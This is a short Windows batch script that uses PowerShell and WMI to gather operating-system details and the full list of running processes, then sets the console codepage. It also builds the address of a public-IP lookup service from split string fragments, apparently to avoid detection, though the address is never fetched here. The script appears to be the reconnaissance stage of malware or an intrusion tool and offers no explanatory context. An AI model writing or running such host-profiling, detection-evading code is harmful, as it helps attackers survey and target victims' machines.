@echo off
powershell -Command "Get-WmiObject Win32_OperatingSystem; Gwmi Win32_Process"
chcp 65001
powershell -Command "$u = 'https://' + 'che' + 'ckip' + '.amazonaws.com'"
